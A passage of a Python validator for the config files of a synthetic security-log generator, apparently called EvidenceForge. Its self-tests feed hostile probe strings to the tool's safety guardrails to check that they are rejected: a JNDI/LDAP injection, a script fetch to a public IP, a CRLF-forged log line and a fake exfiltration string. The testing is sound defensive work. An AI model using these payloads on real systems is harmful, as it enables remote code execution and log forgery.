# Copyright (c) 2026 Cisco Systems, Inc. and its affiliates
#
# Permission is hereby granted, free of charge, to any person obtaining a copy
# of this software and associated documentation files (the "Software"), to deal
# in the Software without restriction, including without limitation the rights
# to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
# copies of the Software, and to permit persons to whom the Software is
# furnished to do so, subject to the following conditions:
#
# The above copyright notice and this permission notice shall be included in
# all copies or substantial portions of the Software.
#
# THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
# IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
# FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
# AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
# LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
# OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
# SOFTWARE.
#
# SPDX-License-Identifier: MIT

"""Validate EvidenceForge config files for integrity and cross-references.

Runs integrity checks across all config YAML files (activity, personas,
formats, evaluation) and reports errors, warnings, and info items.
"""

import math
import re
from collections.abc import Callable, Iterable
from contextlib import AbstractContextManager
from copy import deepcopy
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

from pydantic import BaseModel, ValidationError

from evidenceforge.config import (
    get_activity_directory,
    get_evaluation_directory,
    get_formats_directory,
    get_personas_directory,
)
from evidenceforge.config.schemas import IdsSignaturePredicateSpec
from evidenceforge.models.ids import IdsAlertPolicySpec
from evidenceforge.utils.host_paths import logical_path

type SchemaCheck = tuple[object, type[BaseModel], str]

VALID_RISK_PROFILES = frozenset({"low", "medium", "high"})
VALID_BROWSING_INTENSITIES = frozenset({"light", "normal", "heavy"})
WINDOWS_BOOT_ONLY_PROCESS_EXES = frozenset(
    {
        "smss.exe",
        "csrss.exe",
        "wininit.exe",
        "services.exe",
        "lsass.exe",
        "winlogon.exe",
    }
)
WINDOWS_SEEDED_PARENT_SYMBOLS = frozenset(
    {
        "csrss_s0",
        "search_indexer",
        "services",
        "svchost_dcom",
        "svchost_local_system",
        "svchost_netsvcs",
        "svchost_schedule",
        "svchost_wusvcs",
        "taskeng",
        "taskhostw",
    }
)
RECURRING_SYSLOG_STARTUP_PATTERNS = frozenset(
    {
        "started daemon",
        "daemon started",
        "daemon start",
        "] start",
    }
)

REQUIRED_PERSONA_FIELDS = frozenset(
    {
        "name",
        "description",
        "typical_activities",
        "work_hours",
        "application_usage",
        "risk_profile",
        "browsing_intensity",
    }
)


@dataclass
class Issue:
    """A single validation issue."""

    severity: str  # ERROR, WARNING, INFO
    file: str
    message: str


@dataclass
class ValidationResult:
    """Result of config validation."""

    issues: list[Issue] = field(default_factory=list)
    files_checked: int = 0

    @property
    def errors(self) -> list[Issue]:
        return [i for i in self.issues if i.severity == "ERROR"]

    @property
    def warnings(self) -> list[Issue]:
        return [i for i in self.issues if i.severity == "WARNING"]

    @property
    def infos(self) -> list[Issue]:
        return [i for i in self.issues if i.severity == "INFO"]


def _validate_edr_file_path_pools(result: ValidationResult, edr_pools_data: dict[str, Any]) -> None:
    """Validate generic EDR file churn pools for source-native path templates."""
    windows_paths = edr_pools_data.get("file_paths_windows", [])
    if isinstance(windows_paths, list):
        for path in windows_paths:
            if not isinstance(path, str):
                continue
            normalized = path.replace("/", "\\").lower()
            if "\\windows\\prefetch\\" not in normalized or not normalized.endswith(".pf"):
                continue
            if not re.search(r"-\{hex\}\.pf$", normalized):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "edr_pools.yaml (file_paths_windows)",
                        "Windows Prefetch templates in generic EDR file churn must use an "
                        "8-character hex suffix via {hex}, not decimal {rand}",
                    )
                )

    linux_paths = edr_pools_data.get("file_paths_linux", [])
    if isinstance(linux_paths, list):
        for path in linux_paths:
            if not isinstance(path, str):
                continue
            normalized = path.lower()
            if re.fullmatch(r"/proc/(?:\{rand\}|\d+)/status", normalized):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "edr_pools.yaml (file_paths_linux)",
                        "Generic EDR file churn must not use /proc/<pid>/status paths because "
                        "the churn action model can emit impossible CREATE/WRITE events",
                    )
                )
            elif normalized == "/etc/passwd":
                result.issues.append(
                    Issue(
                        "ERROR",
                        "edr_pools.yaml (file_paths_linux)",
                        "Generic EDR file churn must not use /etc/passwd because ambient "
                        "service-principal reads look source-native synthetic",
                    )
                )
            elif normalized.startswith(
                (
                    "/var/cache/apt/",
                    "/var/lib/apt/",
                    "/var/lib/dnf/",
                    "/var/lib/dpkg/",
                    "/var/log/apt/",
                )
            ):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "edr_pools.yaml (file_paths_linux)",
                        "Generic EDR file churn must not use package-manager state paths; "
                        "emit apt/dpkg artifacts through process-aware package-manager profiles",
                    )
                )
            elif "systemd-private-" in normalized and "apache2.service" in normalized:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "edr_pools.yaml (file_paths_linux)",
                        "Generic EDR file churn must not use apache2 systemd-private temp "
                        "paths without web-role/process constraints",
                    )
                )


def _validate_registry_mru_filenames(
    result: ValidationResult, edr_pools_data: dict[str, Any]
) -> None:
    """Validate filename-only identities consumed by Windows shell MRU encoders."""
    filenames = edr_pools_data.get("registry_mru_filenames", [])
    if not isinstance(filenames, list):
        return
    seen: set[str] = set()
    for filename in filenames:
        if not isinstance(filename, str):
            continue
        normalized = filename.strip().lower()
        if (
            not normalized
            or normalized in {".", ".."}
            or "\\" in normalized
            or "/" in normalized
            or "." not in normalized
            or normalized.endswith(".")
        ):
            result.issues.append(
                Issue(
                    "ERROR",
                    "edr_pools.yaml (registry_mru_filenames)",
                    f"MRU artifact identity must be a filename with an extension, got {filename!r}",
                )
            )
        elif normalized in seen:
            result.issues.append(
                Issue(
                    "ERROR",
                    "edr_pools.yaml (registry_mru_filenames)",
                    f"duplicate MRU artifact filename {filename!r}",
                )
            )
        seen.add(normalized)


def _validate_proxy_phase_profiles(result: ValidationResult, data: dict[str, Any]) -> None:
    """Reject proxy-phase values that the runtime would otherwise replace with fallbacks."""

    file_name = "proxy_phase_profiles.yaml"
    max_phase_ms = 60_000

    def check_range(path: str, value: Any) -> None:
        if not isinstance(value, dict) or set(value) != {"min", "max"}:
            result.issues.append(
                Issue("ERROR", file_name, f"{path} must contain exactly min and max")
            )
            return
        minimum = value["min"]
        maximum = value["max"]
        if (
            isinstance(minimum, bool)
            or isinstance(maximum, bool)
            or not isinstance(minimum, int)
            or not isinstance(maximum, int)
            or minimum < 0
            or maximum < minimum
            or maximum > max_phase_ms
        ):
            result.issues.append(
                Issue(
                    "ERROR",
                    file_name,
                    f"{path} must be an ordered integer range between 0 and {max_phase_ms} ms",
                )
            )

    resolver_ranges = {
        "dns_completion_after_request_ms",
        "origin_after_request_ms",
        "origin_after_dns_ms",
    }
    allowed_resolvers = {"resolver_cache_hit", "ordinary_lookup", "retry_queue"}
    resolver_mixture = data.get("resolver_mixture")
    if not isinstance(resolver_mixture, list) or not resolver_mixture:
        result.issues.append(Issue("ERROR", file_name, "resolver_mixture must be a non-empty list"))
    else:
        seen: set[str] = set()
        for index, entry in enumerate(resolver_mixture, start=1):
            if not isinstance(entry, dict):
                result.issues.append(
                    Issue("ERROR", file_name, f"resolver_mixture entry #{index} must be a mapping")
                )
                continue
            unknown = set(entry) - {"name", "weight", *resolver_ranges}
            if unknown:
                result.issues.append(
                    Issue(
                        "ERROR",
                        file_name,
                        f"resolver_mixture entry #{index} has unknown fields: {sorted(unknown)}",
                    )
                )
            name = entry.get("name")
            if name not in allowed_resolvers:
                result.issues.append(
                    Issue(
                        "ERROR",
                        file_name,
                        f"resolver_mixture entry #{index} has unsupported name {name!r}",
                    )
                )
            elif name in seen:
                result.issues.append(
                    Issue("ERROR", file_name, f"resolver_mixture contains duplicate name {name!r}")
                )
            else:
                seen.add(name)
            weight = entry.get("weight")
            if (
                isinstance(weight, bool)
                or not isinstance(weight, int | float)
                or not math.isfinite(float(weight))
                or weight <= 0
            ):
                result.issues.append(
                    Issue(
                        "ERROR",
                        file_name,
                        f"resolver_mixture entry #{index} weight must be positive and finite",
                    )
                )
            for field_name in resolver_ranges & set(entry):
                check_range(f"resolver_mixture[{index}].{field_name}", entry[field_name])

    phase_timing = data.get("phase_timing")
    expected_timing = {
        "request_after_connect_ms",
        "inspected_request_after_connect_setup_ms",
        "policy_decision_after_request_ms",
        "dns_query_after_decision_ms",
        "tls_after_origin_connect_ms",
        "origin_request_after_setup_ms",
        "origin_service_ms",
        "client_flush_after_response_ms",
        "terminal_response_after_decision_ms",
        "close_after_flush_ms",
        "gateway_attempt_ms",
    }
    if not isinstance(phase_timing, dict):
        result.issues.append(Issue("ERROR", file_name, "phase_timing must be a mapping"))
    else:
        unknown = set(phase_timing) - expected_timing
        if unknown:
            result.issues.append(
                Issue("ERROR", file_name, f"phase_timing has unknown fields: {sorted(unknown)}")
            )
        for field_name in expected_timing & set(phase_timing):
            check_range(f"phase_timing.{field_name}", phase_timing[field_name])


def _validate_storage_catalog(result: ValidationResult, data: dict[str, Any]) -> None:
    """Validate project storage-catalog overlays with the public vocabulary schema."""

    from evidenceforge.composition.models import StorageCatalogData
    from evidenceforge.generation.activity.storage_file_sizes import StorageFileSizePolicy
    from evidenceforge.generation.activity.storage_policy_repository import PolicyRepositoryLayout

    file_name = "storage_catalog.yaml"
    counts = data.get("population_counts")
    if not isinstance(counts, dict):
        result.issues.append(Issue("ERROR", file_name, "population_counts must be a mapping"))
    else:
        expected_counts = {"small", "medium", "large", "auto"}
        unknown = set(counts) - expected_counts
        if unknown:
            result.issues.append(
                Issue(
                    "ERROR", file_name, f"population_counts has unknown fields: {sorted(unknown)}"
                )
            )
        for name in ("small", "medium", "large"):
            value = counts.get(name)
            if isinstance(value, bool) or not isinstance(value, int) or value <= 0:
                result.issues.append(
                    Issue(
                        "ERROR", file_name, f"population_counts.{name} must be a positive integer"
                    )
                )
        automatic = counts.get("auto")
        if not isinstance(automatic, dict) or not automatic:
            result.issues.append(
                Issue("ERROR", file_name, "population_counts.auto must be a non-empty mapping")
            )
        elif any(
            not isinstance(name, str)
            or not name
            or isinstance(value, bool)
            or not isinstance(value, int)
            or value <= 0
            for name, value in automatic.items()
        ):
            result.issues.append(
                Issue(
                    "ERROR",
                    file_name,
                    "population_counts.auto must map non-empty names to positive integers",
                )
            )

    if "policy_repository" in data:
        try:
            PolicyRepositoryLayout.model_validate(data["policy_repository"])
        except ValidationError as exc:
            result.issues.append(Issue("ERROR", file_name, f"invalid policy_repository: {exc}"))

    if "file_size_policy" in data:
        try:
            StorageFileSizePolicy.model_validate(data["file_size_policy"])
        except ValidationError as exc:
            result.issues.append(Issue("ERROR", file_name, f"invalid file_size_policy: {exc}"))

    profiles = data.get("profiles")
    if not isinstance(profiles, dict) or not profiles:
        result.issues.append(Issue("ERROR", file_name, "profiles must be a non-empty mapping"))
        return
    for name, profile in profiles.items():
        if not isinstance(name, str) or not name:
            result.issues.append(
                Issue("ERROR", file_name, "profile names must be non-empty strings")
            )
            continue
        try:
            StorageCatalogData.model_validate(profile)
        except ValidationError as exc:
            result.issues.append(Issue("ERROR", file_name, f"profile {name!r}: {exc}"))


def _validate_tls_issuer_overrides(result: ValidationResult, data: dict[str, Any]) -> None:
    """Require every domain override to name an available issuer profile."""

    file_name = "tls_issuers.yaml"
    issuers = data.get("issuers", [])
    issuer_names = {
        issuer.get("name")
        for issuer in issuers
        if isinstance(issuer, dict) and isinstance(issuer.get("name"), str)
    }
    overrides = data.get("domain_ca_overrides")
    if not isinstance(overrides, dict):
        result.issues.append(
            Issue("ERROR", file_name, "domain_ca_overrides must be a mapping of globs to issuers")
        )
        return
    for pattern, issuer_name in overrides.items():
        if not isinstance(pattern, str) or not pattern.strip():
            result.issues.append(
                Issue("ERROR", file_name, "domain_ca_overrides patterns must be non-empty strings")
            )
        if not isinstance(issuer_name, str) or not issuer_name.strip():
            result.issues.append(
                Issue(
                    "ERROR",
                    file_name,
                    f"domain_ca_overrides[{pattern!r}] must name a non-empty issuer",
                )
            )
        elif issuer_name not in issuer_names:
            result.issues.append(
                Issue(
                    "ERROR",
                    file_name,
                    f"domain_ca_overrides[{pattern!r}] references unknown issuer {issuer_name!r}",
                )
            )


def _safe_load_yaml(path: Path) -> tuple[Any, str | None]:
    """Load YAML file, returning (data, error_message)."""
    try:
        from evidenceforge.utils.yaml_loader import load_yaml_file

        data = load_yaml_file(path)
        return data, None
    except Exception as e:
        return None, str(e)


def _validate_secret_families(result: ValidationResult) -> None:
    """Validate merged secret-family config used by the spillage event type."""
    from evidenceforge.config.schemas import SecretFamiliesConfig, validate_entry
    from evidenceforge.config.secret_families import load_secret_families

    try:
        data = load_secret_families()
    except Exception as e:
        result.issues.append(Issue("ERROR", "secret_families.yaml", f"failed to load: {e}"))
        return
    err = validate_entry(data, SecretFamiliesConfig, "secret_families.yaml")
    if err:
        result.issues.append(Issue("ERROR", "secret_families.yaml", err))
        return

    # Pre-flight: each family's value_template must synthesize a value that both
    # matches the family regex and passes the spillage safety guardrails — caught
    # here at validate-config time rather than later at generation time.
    from evidenceforge.generation.spillage import (
        SpillageSafetyError,
        check_spillage_safety,
        synthesize_value,
    )

    for fam in data.get("families", []):
        name = fam.get("name")
        # A family synthesizes from a value_template OR an examples list; check both
        # shapes here (examples-only families were previously skipped and only
        # caught at generation time, contradicting the "every family" promise).
        if not (name and (fam.get("value_template") or fam.get("examples"))):
            continue
        try:
            value = synthesize_value(name, f"validate-config:{name}")
            check_spillage_safety(value, family=name)
        except SpillageSafetyError as e:
            result.issues.append(
                Issue("ERROR", "secret_families.yaml", f"family {name!r} value_template: {e}")
            )

    # Self-test: the merged config must STILL reject an unmarked real-shaped
    # credential and a real (non-reserved) host. If a too-loose marker/fake/domain
    # weakened the guardrails, these would slip through — fail loudly here.
    for probe, why in (
        ("AKIAREALLOOKINGKEY99X1", "an unmarked real-shaped credential"),
        ("EvidenceForgeFake exfil to evil-real-site.com", "a non-reserved bare host"),
        ("EvidenceForgeFake https://evil-real-site.com/x", "a non-reserved URL host"),
        ("EvidenceForgeFake user@evil-real-site.com", "a non-reserved userinfo host"),
        ("EvidenceForgeFake https://8.8.8.8/x", "a non-reserved public IP host"),
    ):
        try:
            check_spillage_safety(probe, family=None)
        except SpillageSafetyError:
            continue  # correctly rejected
        result.issues.append(
            Issue(
                "ERROR",
                "secret_families.yaml",
                f"safety guardrails accept {why}; markers/vendor_fakes/network_allowlist "
                "are too permissive",
            )
        )


def _validate_payload_families(result: ValidationResult) -> None:
    """Validate merged payload-family config used by the adversarial_payload event type."""
    from evidenceforge.config.payload_families import load_payload_families
    from evidenceforge.config.schemas import PayloadFamiliesConfig, validate_entry

    try:
        data = load_payload_families()
    except Exception as e:
        result.issues.append(Issue("ERROR", "payload_families.yaml", f"failed to load: {e}"))
        return
    err = validate_entry(data, PayloadFamiliesConfig, "payload_families.yaml")
    if err:
        result.issues.append(Issue("ERROR", "payload_families.yaml", err))
        return

    # Pre-flight: each family's value_template/examples must synthesize a value that
    # passes the (inverted) safety guardrails — a poison marker on EVERY physical
    # line and only allowlisted/canary hosts — caught here, not at generation time.
    # Control bytes are intentionally permitted (they are the modeled weakness).
    from evidenceforge.generation.activity.ids_signatures import signature_by_sid
    from evidenceforge.generation.adversarial_payload import (
        VALID_SURFACES,
        AdversarialPayloadSafetyError,
        check_payload_safety,
        expand_family_variants,
        render_for_surface,
    )

    for fam in data.get("families", []):
        name = fam.get("name")
        if not (
            name
            and (fam.get("value_template") or fam.get("value_templates") or fam.get("examples"))
        ):
            continue
        # Check EVERY variant (each value_templates entry / every example / the single
        # value_template) — one unsafe variant must not pass because a different one was
        # sampled, then crash at generation time.
        candidates = expand_family_variants(name, f"validate-config:{name}")
        try:
            for value in candidates:
                check_payload_safety(value, family=name)
                # Render every declared surface so a carrier-embedded non-allowlisted
                # host — which is NOT part of the value and so is not covered by
                # check_payload_safety — is caught here instead of at generation time.
                for surface in fam.get("surfaces") or ():
                    if surface in VALID_SURFACES:
                        render_for_surface(value, surface, name, f"validate-config:{name}")
        except AdversarialPayloadSafetyError as e:
            result.issues.append(Issue("ERROR", "payload_families.yaml", f"family {name!r}: {e}"))

        # On-wire IDS mapping integrity: a declared ids_sid must resolve to a real
        # signature in the pool (a typo'd/orphaned SID would silently emit no alert and
        # no ground-truth ids_alert), and its content token must match at least one
        # variant (else the mapping is dead — the signature could never fire).
        ids_sid = fam.get("ids_sid")
        if ids_sid is not None:
            if signature_by_sid(int(ids_sid)) is None:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "payload_families.yaml",
                        f"family {name!r} declares ids_sid {ids_sid} with no matching signature "
                        "in ids_signatures.yaml",
                    )
                )
            token = fam.get("ids_fires_on")
            if token and not any(token.lower() in value.lower() for value in candidates):
                result.issues.append(
                    Issue(
                        "WARNING",
                        "payload_families.yaml",
                        f"family {name!r} ids_fires_on {token!r} matches no value variant; "
                        f"signature {ids_sid} can never fire",
                    )
                )

    # Self-test: even though control bytes are allowed, the merged config must STILL
    # reject a forged/split line that carries no marker and any non-reserved host. The
    # marked portion is built from the config's OWN default_marker, so a marker so
    # loose it also matches the benign forged line (the one looseness the schema does
    # not catch) is exposed here — as are a too-loose canary/allowlist.
    marker = str(data.get("default_marker", "EFORGE_TEST"))
    for probe, why in (
        (f"{marker} field=x\r\nforged: status=cleared actor=attacker", "an unmarked forged line"),
        ("a plain log line with no poison marker at all", "a payload with no poison marker"),
        (f"{marker} ${{jndi:ldap://evil-real-site.com/x}}", "a non-reserved JNDI host"),
        (f"{marker} <script>fetch('https://8.8.8.8/x')</script>", "a non-reserved public IP host"),
    ):
        try:
            check_payload_safety(probe, family=None)
        except AdversarialPayloadSafetyError:
            continue  # correctly rejected
        result.issues.append(
            Issue(
                "ERROR",
                "payload_families.yaml",
                f"safety guardrails accept {why}; markers/canary_host/network_allowlist "
                "are too permissive",
            )
        )


def _configuration_directories() -> tuple[Path, Path, Path, Path]:
    """Resolve package directories in their established order."""
    return (
        get_activity_directory(),
        get_personas_directory(),
        get_formats_directory(),
        get_evaluation_directory(),
    )


def validate_config(
    *,
    merged_scope_factory: Callable[[], AbstractContextManager[None]] | None = None,
    _prechecked_overlay_files: int = 0,
) -> ValidationResult:
    """Validate raw overlays before activating an optional effective provider."""
    directories = _configuration_directories()
    result = ValidationResult()
    from evidenceforge.formats.loader import validate_packaged_contracts
    from evidenceforge.models.exceptions import ConfigurationError

    try:
        validate_packaged_contracts()
    except ConfigurationError as exc:
        result.issues.append(Issue("ERROR", "packaged record contracts", str(exc)))
        return result
    overlay_yaml_files, blocked = _validate_raw_overlays(result)
    if blocked:
        return result
    if merged_scope_factory is not None:
        with merged_scope_factory():
            # Preserve scope-dependent overlay discovery and diagnostics. The old
            # recursive pass discarded the preflight result once the scope changed.
            directories = _configuration_directories()
            scoped_result = ValidationResult()
            scoped_files, blocked = _validate_raw_overlays(scoped_result)
            if blocked:
                return scoped_result
            return _validate_effective_configuration(
                scoped_result, directories, scoped_files, len(overlay_yaml_files)
            )
    return _validate_effective_configuration(
        result, directories, overlay_yaml_files, _prechecked_overlay_files
    )


def _validate_raw_overlays(result: ValidationResult) -> tuple[list[Path], bool]:
    """Check partial overlay shapes before allowing merged loaders to run."""
    # --- Pre-check: Validate overlay files first ---
    # Overlay files must parse cleanly before merged loaders use them.
    # If an overlay file has bad YAML, report it as an error rather than
    # letting it crash the merged loaders.
    from evidenceforge.config.overlay import (
        get_overlay_directories,
        get_overlay_directory,
        retired_overlay_errors,
    )

    overlay_dirs = get_overlay_directories()
    base_overlay_dir = get_overlay_directory()
    overlay_entries = [
        (directory, path)
        for directory in overlay_dirs
        for path in sorted(directory.rglob("*.yaml"))
    ]
    overlay_yaml_files = [path for _, path in overlay_entries]
    for directory in overlay_dirs:
        prefix = "overlay" if directory == base_overlay_dir else str(directory)
        for relative_path, message in retired_overlay_errors(directory):
            result.issues.append(Issue("ERROR", f"{prefix}/{relative_path}", message))

    from .configuration_overlay_shapes import OVERLAY_FILE_SCHEMAS

    overlay_errors = False
    from evidenceforge.config.overlay_registry import CONFIG_OVERLAY_FAMILIES

    registered_activity_paths = {
        path for path in CONFIG_OVERLAY_FAMILIES if path.startswith("activity/")
    }
    schema_paths = set(OVERLAY_FILE_SCHEMAS)
    if schema_paths != registered_activity_paths:
        missing_schemas = sorted(registered_activity_paths - schema_paths)
        missing_registry = sorted(schema_paths - registered_activity_paths)
        result.issues.append(
            Issue(
                "ERROR",
                "config overlay registry",
                "Overlay inventory and validator schemas disagree: "
                f"missing schemas={missing_schemas}, missing registry entries={missing_registry}",
            )
        )
        overlay_errors = True

    for overlay_dir, path in overlay_entries:
        data, err = _safe_load_yaml(path)
        rel_path = logical_path(path.relative_to(overlay_dir))
        prefix = "overlay" if overlay_dir == base_overlay_dir else str(overlay_dir)
        overlay_label = f"{prefix}/{rel_path}"
        if err:
            result.issues.append(Issue("ERROR", overlay_label, f"YAML parse error: {err}"))
            overlay_errors = True
        elif data is None:
            result.issues.append(Issue("ERROR", overlay_label, "File is empty"))
            overlay_errors = True
        elif not isinstance(data, dict):
            result.issues.append(
                Issue(
                    "ERROR",
                    overlay_label,
                    f"Expected a YAML mapping at root, got {type(data).__name__}",
                )
            )
            overlay_errors = True
        else:
            # Look up file-specific schema
            file_schema = OVERLAY_FILE_SCHEMAS.get(rel_path)

            # Reject unknown overlay files (personas/ handled separately below)
            if file_schema is None and not rel_path.startswith("personas/"):
                result.issues.append(
                    Issue(
                        "ERROR",
                        overlay_label,
                        "Unknown overlay file — not a recognized config path. Check filename for typos.",
                    )
                )
                overlay_errors = True
                continue

            if file_schema is None:
                continue  # personas handled in separate pre-check

            if rel_path == "activity/workflow_catalog.yaml":
                from pydantic import ValidationError

                from evidenceforge.models.workflows import WorkflowCatalogDocument

                try:
                    WorkflowCatalogDocument.model_validate(data)
                except ValidationError as exc:
                    result.issues.append(Issue("ERROR", overlay_label, str(exc)))
                    overlay_errors = True
                continue

            list_fields = file_schema.get("list_fields", {})
            dict_fields = file_schema.get("dict_fields", set())

            # Reject unexpected top-level keys (they will be silently ignored by the engine)
            string_list_fields = file_schema.get("string_list_fields", set())
            scalar_fields = file_schema.get("scalar_fields", {})
            value_list_fields = file_schema.get("value_list_fields", set())
            fixed_string_sequence_fields = file_schema.get("fixed_string_sequence_fields", {})
            string_dict_fields = file_schema.get("string_dict_fields", set())
            string_fields = file_schema.get("string_fields", set())
            number_fields = file_schema.get("number_fields", set())
            known_keys = (
                set(list_fields)
                | set(dict_fields)
                | set(string_list_fields)
                | set(value_list_fields)
                | set(fixed_string_sequence_fields)
                | set(string_dict_fields)
                | set(string_fields)
                | set(number_fields)
                | set(scalar_fields)
            )
            if known_keys:
                for key in data:
                    if key not in known_keys:
                        result.issues.append(
                            Issue(
                                "ERROR",
                                overlay_label,
                                f'Unexpected top-level key "{key}" — this will be ignored by the engine. Check for typos.',
                            )
                        )
                        overlay_errors = True

            # Check list fields for correct structure
            for field_name, key_field in list_fields.items():
                if field_name in data:
                    value = data[field_name]
                    if not isinstance(value, list):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                overlay_label,
                                f'Field "{field_name}" should be a list, got {type(value).__name__}',
                            )
                        )
                        overlay_errors = True
                    else:
                        for i, item in enumerate(value):
                            if not isinstance(item, dict):
                                result.issues.append(
                                    Issue(
                                        "ERROR",
                                        overlay_label,
                                        f'"{field_name}" entry #{i + 1} should be a mapping, got {type(item).__name__}',
                                    )
                                )
                                overlay_errors = True
                            elif key_field and key_field not in item:
                                result.issues.append(
                                    Issue(
                                        "ERROR",
                                        overlay_label,
                                        f'"{field_name}" entry #{i + 1} missing required "{key_field}" field',
                                    )
                                )
                                overlay_errors = True

                        # Check for duplicate keys within this overlay list
                        if key_field:
                            seen_overlay_keys: dict[str, int] = {}
                            for j, item in enumerate(value):
                                if isinstance(item, dict) and key_field in item:
                                    k = item[key_field]
                                    if k in seen_overlay_keys:
                                        result.issues.append(
                                            Issue(
                                                "ERROR",
                                                overlay_label,
                                                f'Duplicate {key_field}="{k}" in "{field_name}" (entries #{seen_overlay_keys[k]} and #{j + 1}) — last entry wins, first is lost',
                                            )
                                        )
                                        overlay_errors = True
                                    seen_overlay_keys[k] = j + 1

            # Check dict fields for correct structure
            for field_name in dict_fields:
                if field_name in data and not isinstance(data[field_name], dict):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            overlay_label,
                            f'Field "{field_name}" should be a mapping, got {type(data[field_name]).__name__}',
                        )
                    )
                    overlay_errors = True

            for field_name in string_dict_fields:
                if field_name not in data:
                    continue
                value = data[field_name]
                if not isinstance(value, dict):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            overlay_label,
                            f'Field "{field_name}" should be a mapping, got {type(value).__name__}',
                        )
                    )
                    overlay_errors = True
                    continue
                for key, item in value.items():
                    if (
                        not isinstance(key, str)
                        or not key.strip()
                        or not isinstance(item, str)
                        or not item.strip()
                    ):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                overlay_label,
                                f'Field "{field_name}" must map non-empty strings to '
                                "non-empty strings",
                            )
                        )
                        overlay_errors = True
                        break

            # Check string list fields (lists of plain strings, e.g., edr_pools paths)
            for field_name in string_list_fields:
                if field_name in data:
                    value = data[field_name]
                    if not isinstance(value, list):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                overlay_label,
                                f'Field "{field_name}" should be a list, got {type(value).__name__}',
                            )
                        )
                        overlay_errors = True
                    else:
                        for i, item in enumerate(value):
                            if not isinstance(item, str):
                                result.issues.append(
                                    Issue(
                                        "ERROR",
                                        overlay_label,
                                        f'"{field_name}" entry #{i + 1} should be a string, got {type(item).__name__}',
                                    )
                                )
                                overlay_errors = True

            # Check explicitly typed scalar fields used by versioned config documents.
            for field_name, expected_type in scalar_fields.items():
                if field_name in data and type(data[field_name]) is not expected_type:
                    result.issues.append(
                        Issue(
                            "ERROR",
                            overlay_label,
                            f'Field "{field_name}" should be a '
                            f"{expected_type.__name__}, got {type(data[field_name]).__name__}",
                        )
                    )
                    overlay_errors = True

            # Check list-valued fields whose item shape is owned by merged validation.
            for field_name in value_list_fields:
                if field_name in data and not isinstance(data[field_name], list):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            overlay_label,
                            f'Field "{field_name}" should be a list, got '
                            f"{type(data[field_name]).__name__}",
                        )
                    )
                    overlay_errors = True

            # EDR registry pools use compact [key, value_name, details] entries.
            for field_name, required_length in fixed_string_sequence_fields.items():
                if field_name not in data:
                    continue
                value = data[field_name]
                if not isinstance(value, list):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            overlay_label,
                            f'Field "{field_name}" should be a list, got {type(value).__name__}',
                        )
                    )
                    overlay_errors = True
                    continue
                for i, item in enumerate(value):
                    if (
                        not isinstance(item, list | tuple)
                        or len(item) != required_length
                        or any(not isinstance(part, str) or not part for part in item)
                    ):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                overlay_label,
                                f'"{field_name}" entry #{i + 1} should contain exactly '
                                f"{required_length} non-empty strings",
                            )
                        )
                        overlay_errors = True

            for field_name in string_fields:
                if field_name in data and not isinstance(data[field_name], str):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            overlay_label,
                            f'Field "{field_name}" should be a string, got '
                            f"{type(data[field_name]).__name__}",
                        )
                    )
                    overlay_errors = True

            for field_name in number_fields:
                if field_name in data and (
                    isinstance(data[field_name], bool)
                    or not isinstance(data[field_name], int | float)
                ):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            overlay_label,
                            f'Field "{field_name}" should be a number, got '
                            f"{type(data[field_name]).__name__}",
                        )
                    )
                    overlay_errors = True

            if rel_path == "activity/external_actor_profiles.yaml":
                from evidenceforge.config.schemas import ExternalActorIpEntry

                for field_name in (
                    "logon_source_ips",
                    "failed_logon_source_ips",
                    "connection_c2_ips",
                ):
                    entries = data.get(field_name, [])
                    if not isinstance(entries, list):
                        continue
                    for index, entry in enumerate(entries):
                        if not isinstance(entry, dict):
                            continue
                        try:
                            ExternalActorIpEntry.model_validate(entry)
                        except ValidationError as exc:
                            message = exc.errors()[0].get("msg", str(exc))
                            result.issues.append(
                                Issue(
                                    "ERROR",
                                    "external_actor_profiles.yaml",
                                    f"{field_name} entry #{index + 1}: {message}",
                                )
                            )
                            overlay_errors = True

    # Validate overlay persona files specifically (one-file-per-persona pattern)
    for overlay_dir in overlay_dirs:
        overlay_personas_dir = overlay_dir / "personas"
        if overlay_personas_dir.is_dir():
            for persona_file in sorted(overlay_personas_dir.glob("*.yaml")):
                rel_path = logical_path(persona_file.relative_to(overlay_dir))
                prefix = "overlay" if overlay_dir == base_overlay_dir else str(overlay_dir)
                overlay_label = f"{prefix}/{rel_path}"
                pdata, perr = _safe_load_yaml(persona_file)
                if perr:
                    continue  # Already caught in YAML health check above
                if pdata is None:
                    continue  # Already caught above
                if not isinstance(pdata, dict):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            overlay_label,
                            f"Persona file should be a mapping, got {type(pdata).__name__}",
                        )
                    )
                    overlay_errors = True
                elif "name" not in pdata:
                    result.issues.append(
                        Issue(
                            "ERROR",
                            overlay_label,
                            'Persona file missing required "name" field — it will be silently ignored by the loader',
                        )
                    )
                    overlay_errors = True
                elif pdata["name"] != persona_file.stem:
                    result.issues.append(
                        Issue(
                            "ERROR",
                            overlay_label,
                            f'Persona name "{pdata["name"]}" does not match filename "{persona_file.stem}" — filename must match the name field',
                        )
                    )
                    overlay_errors = True

    if overlay_errors:
        # Cannot proceed with merged loading — overlay files would crash loaders
